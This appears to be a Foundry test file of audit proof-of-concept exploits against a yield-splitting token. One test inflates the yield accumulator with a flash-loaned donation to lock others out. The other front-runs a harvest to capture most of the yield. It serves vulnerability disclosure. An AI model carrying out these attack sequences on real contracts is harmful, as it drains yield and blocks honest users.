// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {HarnessToken} from "../YieldSplit.t.sol";

contract AuditPoC is Test {
    HarnessToken token;
    address claimer = address(0xCAFE);
    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    address attacker = address(0xBAD);

    function setUp() public {
        HarnessToken impl = new HarnessToken();
        bytes memory data = abi.encodeWithSelector(HarnessToken.initialize.selector, "Stake", "STK", address(this));
        token = HarnessToken(address(new ERC1967Proxy(address(impl), data)));
        token.setYieldClaimer(claimer);
    }

    /// Accumulator inflation at launch: attacker is first depositor with 1 wei, keeps 100%,
    /// "donates" a large (flash-loaned) amount to the vault position, reclaims it all as kept
    /// yield and burns it back out. Net cost ~0 (gas + flash fee). accYieldPerToken is now ~X*1e27,
    /// which caps total keeper weight at ~uint256.max/acc forever.
    function test_AccumulatorInflation_DisablesYieldSplit() public {
        uint256 X = 1_000_000 ether; // flash-loaned; fully recovered below
        vm.startPrank(attacker);
        token.mint(attacker, 1);
        token.setYieldSplit(10_000);
        vm.stopPrank();

        token.addYield(X); // == transferring vault shares straight to the token contract

        address sink = address(0x5111C);
        vm.prank(attacker);
        token.claimKeptYield(sink); // claim to a fresh, non-keeper address
        uint256 got = token.balanceOf(sink);
        vm.prank(sink);
        token.burn(got, sink);
        assertGe(got, X, "attacker recovers the whole donation");

        // Attacker parks a modest 11k-token keeper position that fills the cap.
        vm.prank(attacker);
        token.mint(attacker, 11_000 ether);

        // Honest users: plain deposits still work...
        vm.prank(alice);
        token.mint(alice, 1_000_000 ether);
        // ...but nobody else can ever opt into keeping yield,
        vm.startPrank(bob);
        token.mint(bob, 1_000 ether);
        vm.expectRevert(); // arithmetic overflow in _attach
        token.setYieldSplit(10_000);
        vm.stopPrank();
        // ...and any transfer/mint that credits the keeper reverts.
        vm.prank(alice);
        vm.expectRevert();
        token.transfer(attacker, 1_000 ether);
    }

    /// JIT capture of a discrete yield step (vault whose share price jumps on harvest / interest relay).
    function test_JITYieldCapture_StepVault() public {
        vm.prank(alice);
        token.mint(alice, 100_000 ether); // long-term holder, donates everything

        // Attacker sees the harvest tx in the mempool and front-runs it with a flash-loaned deposit.
        vm.startPrank(attacker);
        token.setYieldSplit(10_000);
        token.mint(attacker, 9_900_000 ether);
        vm.stopPrank();

        token.addYield(1_000 ether); // the harvest / interest relay lands

        vm.startPrank(attacker);
        token.claimKeptYield(attacker);
        uint256 bal = token.balanceOf(attacker);
        token.burn(bal, attacker);
        vm.stopPrank();

        uint256 profit = bal - 9_900_000 ether;
        emit log_named_decimal_uint("attacker profit", profit, 18);
        emit log_named_decimal_uint("left for donated pool", token.yieldAccrued(), 18);
        assertGt(profit, 980 ether, "attacker took ~99% of the step");
    }
}
